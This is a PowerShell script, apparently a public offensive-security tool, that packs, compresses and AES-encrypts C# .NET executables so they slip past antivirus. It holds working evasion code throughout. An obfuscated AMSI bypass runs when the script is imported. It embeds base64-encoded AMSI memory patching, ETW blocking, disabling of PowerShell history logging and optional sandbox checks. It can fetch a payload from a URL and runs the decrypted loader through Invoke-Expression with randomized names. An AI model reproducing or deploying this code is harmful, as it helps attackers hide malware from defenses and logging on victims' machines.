# ========================================================================================================================
# 'Invoke-PoSH-CsharpPacker' allows to pack and encrypt offensive (C#) .NET executable files in order to bypass AV solutions
# Author: https://github.com/JFR-C / GNU General Public License v3.0
# ========================================================================================================================
# Features:
# - AES encryption and GZip/Deflate compression (based on 'Xencrypt')
# - AMSI bypass
# - Blocking Event Tracing for Windows (ETW)
# - Disabling PowerShell history logging
# - Basic sandbox evasion techniques (optional -sandbox)
# ========================================================================================================================
# Usage: 
# > Import-Module ./Invoke-PoSH-CsharpPacker.ps1
# > Invoke-PoSH-CsharpPacker -FileUrl https://URL/Csharp-binary.exe -OutFile C:\path\Packed-Csharp-binary.ps1
# > Invoke-PoSH-CsharpPacker -FilePath C:\path\Csharp-binary.exe -OutFile C:\path\Packed-Csharp-binary.ps1
# ========================================================================================================================

Write-Output "
   ___    _                     ___         _           
  / __|__| |_  ___ _ _ _ __ ___| _ \___  __| |_____ _ _ 
 | (__(_-< ' \/ _ | '_| '_ \___|  _/ _ |/ _| / / -_) '_|
  \___/__/_||_\__,|_| | .__/   |_| \__,_\__|_\_\___|_|  
                      |_|                               v2.3

Usage: 
> Import-Module ./Invoke-PoSH-CsharpPacker.ps1
> Invoke-PoSH-CsharpPacker -FileUrl https://URL/Csharp-binary.exe -OutFile C:\path\Packed-Csharp-binary.ps1
> Invoke-PoSH-CsharpPacker -FilePath C:\path\Csharp-binary.exe -OutFile C:\path\Packed-Csharp-binary.ps1

Features:
[*] AES encryption and GZip/Deflate compression (based on 'Xencrypt')
[*] AMSI bypass
[*] Blocking Event Tracing for Windows (ETW)
[*] Disabling PowerShell history logging
[*] Basic sandbox evasion techniques (optional -sandbox)
"

# ''A'''M''S''I''-''B''Y''P''A''S''S''
[Runtime.InteropServices.Marshal]::WriteInt32([Ref].ASSeMBly.GEtTYPe(("{5}{2}{0}{1}{3}{6}{4}" -f 'ut',('o'+'ma'+'t'+''+'ion.'),'.A',('Am'+''+'s'+'iU'+'t'+''),'ls',('S'+'yste'+'m.'+'M'+'anag'+'e'+'men'+'t'),'i')).GEtFieLd(("{2}{0}{1}" -f 'i',('Co'+'n'+'text'),('am'+'s')),[Reflection.BindingFlags]("{4}{2}{3}{0}{1}" -f('b'+'lic,Sta'+'ti'),'c','P','u',('N'+'on'))).GEtVaLUe($0x00),0x41414141);

function Invoke-PoSH-CsharpPacker {
	
	[CmdletBinding()]
	Param (
        [Parameter(ValueFromPipeline,ValueFromPipelineByPropertyName)]
        [string] $Filepath,
		 
        [Parameter(ValueFromPipeline,ValueFromPipelineByPropertyName)]
        [string] $Fileurl,
		
        [Parameter(Mandatory,ValueFromPipeline,ValueFromPipelineByPropertyName)]
        [string] $Outfile = $(Throw("-OutFile is required")),
		
	[Parameter(ValueFromPipeline,ValueFromPipelineByPropertyName)]
        [switch] $Sandbox
		)

    Process {

        $TempNETAssemblyLoaderFile = "C:\Windows\Temp\templatefile.ps1"
        $NETAssemblyLoaderFilePart1 = ([Text.Encoding]::ASCII.GetString([Convert]::FromBase64String("RnVuY3Rpb24gSW52b2tlLVBhY2tlZC1ORVQtRXhlY3V0YWJsZSB7CiAgICBQYXJhbSAoCiAgICAgICAgW3N0cmluZ1tdXSAkQXJndW1lbnRzID0gIiIKICAgICkKCSRBc3NlbWJseV9kYXRhQjY0ID0gIg==")))		
        $NETAssemblyLoaderFilePart2 = ([Text.Encoding]::ASCII.GetString([Convert]::FromBase64String("IgoJJERlY29kZWRfTkVUYXNzZW1ibHkgPSBbU3lzdGVtLkNvbnZlcnRdOjpGcm9tQmFzZTY0U3RyaW5nKCRBc3NlbWJseV9kYXRhQjY0KQkKCiAgICAkcmVhbFN0ZE91dCA9IFtDb25zb2xlXTo6T3V0CiAgICAkcmVhbFN0ZEVyciA9IFtDb25zb2xlXTo6RXJyb3IKICAgICRzdGRPdXRXcml0ZXIgPSBOZXctT2JqZWN0IElPLlN0cmluZ1dyaXRlcgogICAgJHN0ZEVycldyaXRlciA9IE5ldy1PYmplY3QgSU8uU3RyaW5nV3JpdGVyCiAgICBbQ29uc29sZV06OlNldE91dCgkc3RkT3V0V3JpdGVyKQogICAgW0NvbnNvbGVdOjpTZXRFcnJvcigkc3RkRXJyV3JpdGVyKQoJJGFzc2VtYmx5ID0gW1JlZmxlY3Rpb24uQXNzZW1ibHldOjpMb2FkKFtieXRlW11dJERlY29kZWRfTkVUYXNzZW1ibHkpCiAgICAkYWwgPSBOZXctT2JqZWN0IC1UeXBlTmFtZSBDb2xsZWN0aW9ucy5BcnJheUxpc3QKICAgICRhbC5hZGQoJEFyZ3VtZW50cykgfCBPdXQtTnVsbAogICAgdHJ5IHsKICAgICAgICAkYXNzZW1ibHkuRW50cnlQb2ludC5JbnZva2UoJG51bGwsICRhbC5Ub0FycmF5KCkpCiAgICB9CiAgICBjYXRjaCBbTWFuYWdlbWVudC5BdXRvbWF0aW9uLk1ldGhvZEludm9jYXRpb25FeGNlcHRpb25dIHsKICAgICAgICBXcml0ZS1XYXJuaW5nICRfCiAgICB9CiAgICBmaW5hbGx5IHsKICAgICAgICBbQ29uc29sZV06OlNldE91dCgkcmVhbFN0ZE91dCkKICAgICAgICBbQ29uc29sZV06OlNldEVycm9yKCRyZWFsU3RkRXJyKQogICAgICAgICRvdXRwdXQgPSAkc3RkT3V0V3JpdGVyLlRvU3RyaW5nKCkKICAgICAgICAkb3V0cHV0ICs9ICRzdGRFcnJXcml0ZXIuVG9TdHJpbmcoKTsKICAgICAgICBXcml0ZS1PdXRwdXQgJG91dHB1dAogICAgfQp9Cg==")))

        if ($Filepath) {
        Write-Output "[*] Loading the .NET executable file: '$($Filepath)"
        $Assembly_dataB64 = ([Convert]::ToBase64String([IO.File]::ReadAllBytes($Filepath)))
        Write-Output "[*] Creating the .NET executable loader script"
        [System.IO.File]::WriteAllText($TempNETAssemblyLoaderFile, $NETAssemblyLoaderFilePart1);
        [System.IO.File]::AppendAllText($TempNETAssemblyLoaderFile, $Assembly_dataB64);
        [System.IO.File]::AppendAllText($TempNETAssemblyLoaderFile, $NETAssemblyLoaderFilePart2);		
        }
        elseif ($Fileurl){
        Write-Output "[*] Downloading the remote .NET executable file: '$($Fileurl)'"
        $NETassemblyfile = ([net.webclient]::new()).downloaddata($Fileurl)
        $Assembly_dataB64 = [Convert]::ToBase64String($NETassemblyfile)
        Write-Output "[*] Creating the .NET executable loader script"
        [System.IO.File]::WriteAllText($TempNETAssemblyLoaderFile, $NETAssemblyLoaderFilePart1);
        [System.IO.File]::AppendAllText($TempNETAssemblyLoaderFile, $Assembly_dataB64);
        [System.IO.File]::AppendAllText($TempNETAssemblyLoaderFile, $NETAssemblyLoaderFilePart2);
        }
		
        $paddingmodes = 'PKCS7','ISO10126','ANSIX923','Zeros'
        $paddingmode = $paddingmodes | Get-Random
        $ciphermodes = 'ECB','CBC'
        $ciphermode = $ciphermodes | Get-Random

        $keysizes = 128,192,256
        $keysize = $keysizes | Get-Random

        $compressiontypes = 'Gzip','Deflate'
        $compressiontype = $compressiontypes | Get-Random

        Write-Output "[*] File compression (GZip/Deflate)"
        $TempNETAssemblyLoaderFileRead = [System.IO.File]::ReadAllBytes($TempNETAssemblyLoaderFile)
        Del "C:\Windows\Temp\templatefile.ps1"
        [System.IO.MemoryStream] $output = New-Object System.IO.MemoryStream
        if ($compressiontype -eq "Gzip") {
            $compressionStream = New-Object System.IO.Compression.GzipStream $output, ([IO.Compression.CompressionMode]::Compress)
        } 
	elseif ( $compressiontype -eq "Deflate") {
            $compressionStream = New-Object System.IO.Compression.DeflateStream $output, ([IO.Compression.CompressionMode]::Compress)
        }
      	$compressionStream.Write( $TempNETAssemblyLoaderFileRead, 0, $TempNETAssemblyLoaderFileRead.Length )
        $compressionStream.Close()
        $output.Close()
        $compressedBytes = $output.ToArray()

        $aesManaged = New-Object "System.Security.Cryptography.AesManaged"
        if ($ciphermode -eq 'CBC') {
            $aesManaged.Mode = [System.Security.Cryptography.CipherMode]::CBC
        } 
	elseif ($ciphermode -eq 'ECB') {
            $aesManaged.Mode = [System.Security.Cryptography.CipherMode]::ECB
        }
        if ($paddingmode -eq 'PKCS7') {
            $aesManaged.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
        } 
        elseif ($paddingmode -eq 'ISO10126') {
            $aesManaged.Padding = [System.Security.Cryptography.PaddingMode]::ISO10126
        } 
        elseif ($paddingmode -eq 'ANSIX923') {
            $aesManaged.Padding = [System.Security.Cryptography.PaddingMode]::ANSIX923
        } 
        elseif ($paddingmode -eq 'Zeros') {
            $aesManaged.Padding = [System.Security.Cryptography.PaddingMode]::Zeros
        }

        $aesManaged.BlockSize = 128
        $aesManaged.KeySize = 256
        $aesManaged.GenerateKey()
        $b64key = [System.Convert]::ToBase64String($aesManaged.Key)

        Write-Output "[*] File encryption (AES)"
        $encryptor = $aesManaged.CreateEncryptor()
        $encryptedData = $encryptor.TransformFinalBlock($compressedBytes, 0, $compressedBytes.Length);
        [byte[]] $fullData = $aesManaged.IV + $encryptedData
        $aesManaged.Dispose()
        $b64encrypted = [System.Convert]::ToBase64String($fullData)
        
        $AssemblyLoaderFileFile = ''
        
	if ($sandbox) {	
        Write-Output "[*] Adding basic sandbox checks"
        $code_fixed_order1 += '${17} = "cSAiV09SS0dST1VQIikge2V4aXR9IGVsc2VpZiAoVCdlJ3MndCctUEF0SCBWYXInaSdhJ2InbGU6"' + "`r`n"
        $AssemblyLoaderFileFile += $code_fixed_order1 -join ''
        $code_fixed_order2 += '${18} = [System.Text.Encoding]::ASCII.GetString([System.Convert]::FromBase64String("aWYgKChHZXQtV01JT2JqZWN0IC1DbGFzcyBXaW4zMl9Db21wdXRlclN5c3RlbSkuRG9tYWluIC1l"+${17}+"UFMnRCdlJ2IndWdDT050ZVh0KSB7ZXhpdH0gZWxzZSB7Uyd0J2EnUlQtU2xFJ0VwIC1zIDYwfTs="))' + "`r`n"
        $AssemblyLoaderFileFile += $code_fixed_order2 -join ''
	$code_fixed_order3 += "iN'v'Oke-exPReS'S'iOn"+'(${18})' + "`r`n"
        $AssemblyLoaderFileFile += $code_fixed_order3 -join ''
        }
 
        Write-Output "[*] Adding 'A'M'S'I' bypass"
        $code_fixed_order4 += '${9} = "SW1wbGVtZW50YXRpb25GbGFncygnUnVudGltZSwgTWFuYWdlZCcpCiAgICAkdHlwZS5EZWZpbmVNZXRob2QoJ0ludm9rZScsICdQdWJsaWMsIEhpZGVCeVNpZywgTmV3U2xvdCwgVmlydHVhbCcsJHJldHVyblR5cGUsICRwYXJhbWV0ZXJzKS5TZXRJbXBsZW1lbnRhdGlvbkZsYWdzKCdSdW50aW1lLCBNYW5hZ2VkJykKICAgIHJldHVybiAkdHlwZS5DcmVhdGVUeXBlKCkKfQokUmRUZ1VqVmM9KC1qb2luKFtyZWdleF06Ok1hdGNoZXMoIjQxNmQ3MzY5NTM2MzYxNmU0Mjc1NjY2NjY1NzIiLCAnLi4nKXwle1tjaGFyXShbY29udmVydF06OlRvVUludDMyKCRfLlZhbHVlLDE2KSl9KSkKW0ludFB0cl0kZnVuY0FkZHIgPSBTb05mVGdLIGFtc2kuZGxsICRSZFRnVWpWYwokaUlpT2xrID0gW0xvbmddJGZ1bmNBZGRyICsgMzMKJFl5VHJGZ20gPSBbSW50UHRyXSRpSWlPbGsKJHBhdGNoQnl0ZXMgPSAoW2J5dGVbXV0oNzIsNDksMjE5KSkKJHdwbVR5cGUgPSBPaFRtTmNEZiBAKFtJbnRQdHJdLFtJbnRQdHJdLFtCeXRlW11dLFtVSW50MzJdLFtVSW50MzJdLk1ha2VCeVJlZlR5cGUoKSkgKFtCb29sXSkKJHdwbSA9IFtTeXN0ZW0uUnVudGltZS5JbnRlcm9wU2VydmljZXMuTWFyc2hhbF06OkdldERlbGVnYXRlRm9yRnVuY3Rpb25Qb2ludGVyKChTb05mVGdLIGtlcm5lbDMyLmRsbCBXcml0ZVByb2Nlc3NNZW1vcnkpLCR3cG1UeXBlKQokZ2NwVHlwZSA9IE9oVG1OY0RmIEAoKSAoW0ludFB0cl0pCiRnY3AgPSBbU3lzdGVtLlJ1bnRpbWUuSW50ZXJvcFNlcnZpY2VzLk1hcnNoYWxdOjpHZXREZWxlZ2F0ZUZvckZ1bmN0aW9uUG9pbnRlcigoU29OZlRnSyBrZXJuZWwzMi5kbGwgR2V0Q3VycmVudFByb2Nlc3MpLCRnY3BUeXBlKQokaFByb2MgPSAkZ2NwLkludm9rZSgpCiRGdE5kUXpYID0gMAokd3BtLkludm9rZSgkaFByb2MsICRZeVRyRmdtLCAkcGF0Y2hCeXRlcywgW1VJbnQzMl0kcGF0Y2hCeXRlcy5MZW5ndGgsIFtyZWZdJEZ0TmRRelgpIHwgT3V0LU51bGwKV3JpdGUtSG9zdCAiU3VjY2VzcyEi"' + "`r`n"
        $AssemblyLoaderFileFile += $code_fixed_order4 -join ''
        $code_fixed_order5 += '${10} = "ZnVuY3Rpb24gU29OZlRnSyB7CiAgICBQYXJhbSAoJG1vZHVsZSwgJGZ1bmN0aW9uX25hbWUpCiAgICAkYXNzZW0gPSAoW0FwcERvbWFpbl06OkN1cnJlbnREb21haW4uR2V0QXNzZW1ibGllcygpIHwgV2hlcmUtT2JqZWN0IHsgJF8uR2xvYmFsQXNzZW1ibHlDYWNoZSAtQW5kICRfLkxvY2F0aW9uLlNwbGl0KCdcXCcpWy0xXS5FcXVhbHMoJ1N5cycrJ3RlbS5kbGwnKSB9KS5HZXRUeXBlKCdNaWNyb3NvZnQuV2luMzIuVW5zYWZlTmF0aXZlTWV0aG9kcycpCiAgICAkdG1wPUAoKTskYXNzZW0uR2V0TWV0aG9kcygpIHwgRm9yRWFjaC1PYmplY3Qge0lmKCRfLk5hbWUgLWVxICJHZXRQcm9jQWRkcmVzcyIpIHskdG1wKz0kX319CiAgICAkYWRkcmVzcyA9ICR0bXBbMF0uSW52b2tlKCRudWxsLCBAKCgkYXNzZW0uR2V0TWV0aG9kKCdHZXRNb2R1bGVIYW5kbGUnKSkuSW52b2tlKCRudWxsLEAoJG1vZHVsZSkpLCAkZnVuY3Rpb25fbmFtZSkpCiAgICByZXR1cm4gJGFkZHJlc3MKfQpmdW5jdGlvbiBPaFRtTmNEZiB7CiAgICBwYXJhbShbVHlwZVtdXSRwYXJhbWV0ZXJzLFtUeXBlXSRyZXR1cm5UeXBlID0gW1ZvaWRdKQogICAgJHR5cGUgPSBbQXBwRG9tYWluXTo6Q3VycmVudERvbWFpbi5EZWZpbmVEeW5hbWljQXNzZW1ibHkoKE5ldy1PYmplY3QgUmVmbGVjdGlvbi5Bc3NlbWJseU5hbWUoJ1JlZmxlY3RlZERlbGVnYXRlJykpLFtSZWZsZWN0aW9uLkVtaXQuQXNzZW1ibHlCdWlsZGVyQWNjZXNzXTo6UnVuKS5EZWZpbmVEeW5hbWljTW9kdWxlKCdJbk1lbW9yeU1vZHVsZScsJGZhbHNlKS5EZWZpbmVUeXBlKCdNeURlbGVnYXRlVHlwZScsICdDbGFzcywgUHVibGljLCBTZWFsZWQsIEFuc2lDbGFzcywgQXV0b0NsYXNzJyxbTXVsdGljYXN0RGVsZWdhdGVdKQogICAgJHR5cGUuRGVmaW5lQ29uc3RydWN0b3IoJ1JUU3BlY2lhbE5hbWUsIEhpZGVCeVNpZywgUHVibGljJyxbUmVmbGVjdGlvbi5DYWxsaW5nQ29udmVudGlvbnNdOjpTdGFuZGFyZCwkcGFyYW1ldGVycykuU2V0"' + "`r`n"
        $AssemblyLoaderFileFile += $code_fixed_order5 -join ''
        $code_fixed_order6 += '${11} = [System.Text.Encoding]::ASCII.GetString([System.Convert]::FromBase64String(${10}+${9}))' + "`r`n"
        $AssemblyLoaderFileFile += $code_fixed_order6 -join ''
        $code_fixed_order7 += "iN'v'Oke-exPReS'S'iOn"+'(${11})' + "`r`n"
        $AssemblyLoaderFileFile += $code_fixed_order7 -join ''
        
        Write-Output "[*] Adding 'E'T'W' bypass" 
        $code_fixed_order8 += '${12} = "R5cGUoJ1N5c3RlbS5NYW5hJysnZ2VtZW50LkF1dG8nKydtYXRpb24uVHJhY2luZy5QU0V0Jysnd0xvZ1ByJysnb3ZpZGVyJykuR0V0RmllTEQoJ2V0Jysnd1Byb3YnKydpZGVyJywnTm9uUCcrJ3VibGljLFN0YXRpYycpLkdlVFZhTHVlKCRudWxsKSwwKQ=="' + "`r`n"
        $AssemblyLoaderFileFile += $code_fixed_order8 -join ''
        $code_fixed_order9 += '${13} = "W1JlZmxlQ3RpT04uQXNzRU1ibHldOjpMT0FkV2l0aFBBUnRpYWxOYU1lKCdTeXN0ZW0uQ29yZScpLkdlVFRZUGUoJ1N5c3QnKydlbS5EaWFnbicrJ29zdGljcy5FdmUnKydudGluZy5FdmVuJysndFByb3ZpZGVyJykuR2V0RmllbGQoJ21fZW5hYmxlZCcsJ05vblB1YmxpYyxJbnN0YW5jZScpLlNldFZhbHVlKFtSZWZdLkFzU0VtYkxZLkdldF"' + "`r`n"
        $AssemblyLoaderFileFile += $code_fixed_order9 -join ''
        $code_fixed_order10 += '${14} = ([Text.Encoding]::ASCII.GetString([Convert]::FromBase64String(${13}+${12})))' + "`r`n"
        $AssemblyLoaderFileFile += $code_fixed_order10 -join ''
        $code_fixed_order11 += "iN'v'Oke-exPReS'S'iOn"+'(${14})' + "`r`n"
        $AssemblyLoaderFileFile += $code_fixed_order11 -join ''
        
        Write-Output "[*] Disabling PoSh history logging"
        $code_fixed_order12 += '${15} = "U2V0LVBTUmVBZExJbmVPcFRpb24g"' + "`r`n"
        $AssemblyLoaderFileFile += $code_fixed_order12 -join ''
        $code_fixed_order13 += '${16} = ([Text.Encoding]::ASCII.GetString([Convert]::FromBase64String(${15}+"LUhpc3RvcnlTYXZlU3R5bGUgU2F2J2VOJ290aCdpbidn")))' + "`r`n"
        $AssemblyLoaderFileFile += $code_fixed_order13 -join ''
        $code_fixed_order14 += "iN'v'Oke-exPReS'S'iOn"+'(${16})' + "`r`n"
        $AssemblyLoaderFileFile += $code_fixed_order14 -join ''
        
        $Code_alternatives  = @()
        $Code_alternatives += '${2} = [System.Convert]::FromBase64String("{0}")' + "`r`n"
        $Code_alternatives += '${3} = [System.Convert]::FromBase64String("{1}")' + "`r`n"
        $Code_alternatives += '${4} = New-Object "System.Security.Cryptography.AesManaged"' + "`r`n"
        $Code_alternatives_shuffled = $Code_alternatives | Sort-Object {Get-Random}
        $AssemblyLoaderFileFile += $Code_alternatives_shuffled -join ''
        
        $Code_alternatives  = @()
        $Code_alternatives += '${4}.Mode = [System.Security.Cryptography.CipherMode]::'+$ciphermode + "`r`n"
        $Code_alternatives += '${4}.Padding = [System.Security.Cryptography.PaddingMode]::'+$paddingmode + "`r`n"
        $Code_alternatives += '${4}.BlockSize = 128' + "`r`n"
        $Code_alternatives += '${4}.KeySize = '+$keysize + "`n" + '${4}.Key = ${3}' + "`r`n"
        $Code_alternatives += '${4}.IV = ${2}[0..15]' + "`r`n"
        $Code_alternatives_shuffled = $Code_alternatives | Sort-Object {Get-Random}
        $AssemblyLoaderFileFile += $Code_alternatives_shuffled -join ''

        $Code_alternatives  = @()
        $Code_alternatives += '${6} = New-Object System.IO.MemoryStream(,${4}.CreateDecryptor().TransformFinalBlock(${2},16,${2}.Length-16))' + "`r`n"
        $Code_alternatives += '${7} = New-Object System.IO.MemoryStream' + "`r`n"
        $Code_alternatives_shuffled = $Code_alternatives | Sort-Object {Get-Random}
        $AssemblyLoaderFileFile += $Code_alternatives_shuffled -join ''

        if ($compressiontype -eq "Gzip") {
            $AssemblyLoaderFileFile += '${5} = New-Object System.IO.Compression.GzipStream ${6}, ([IO.Compression.CompressionMode]::Decompress)'    + "`r`n"
        } 
        elseif ( $compressiontype -eq "Deflate") {
            $AssemblyLoaderFileFile += '${5} = New-Object System.IO.Compression.DeflateStream ${6}, ([IO.Compression.CompressionMode]::Decompress)' + "`r`n"
        }
        $AssemblyLoaderFileFile += '${5}.CopyTo(${7})' + "`r`n"

        $Code_alternatives  = @()
        $Code_alternatives += '${5}.Close()' + "`r`n"
        $Code_alternatives += '${4}.Dispose()' + "`r`n"
        $Code_alternatives += '${6}.Close()' + "`r`n"
        $Code_alternatives += '${8} = [System.Text.Encoding]::UTF8.GetString(${7}.ToArray())' + "`r`n"
        $Code_alternatives_shuffled = $Code_alternatives | Sort-Object {Get-Random}
        $AssemblyLoaderFileFile += $Code_alternatives_shuffled -join ''

        $AssemblyLoaderFileFile += ('Invoke-Expression','IEX' | Get-Random)+'(${8})' + "`r`n"
        
        $code = $AssemblyLoaderFileFile -f $b64encrypted, $b64key, (Create-Random-Var), (Create-Random-Var), (Create-Random-Var), (Create-Random-Var), (Create-Random-Var), (Create-Random-Var), (Create-Random-Var), (Create-Random-Var), (Create-Random-Var), (Create-Random-Var), (Create-Random-Var), (Create-Random-Var), (Create-Random-Var), (Create-Random-Var), (Create-Random-Var), (Create-Random-Var), (Create-Random-Var), (Create-Random-Var)
        $TempNETAssemblyLoaderFileRead = [System.Text.Encoding]::UTF8.GetBytes($Code)
        
        Write-Output "[*] The obfuscated & encrypted .NET executable loader script has been saved: '$($Outfile)' ..."
        [System.IO.File]::WriteAllText($Outfile,$Code)
        Write-Output "[+] Done!"
	}
}

function Create-Random-Var() {
        $set = "abcdefghijkmnopqrstuvwxyzABCDEFGHIJKLMNOP0123456789"
        (1..(4 + (Get-Random -Maximum 8)) | %{ $set[(Get-Random -Minimum 1 -Maximum $set.Length)] } ) -join ''
}
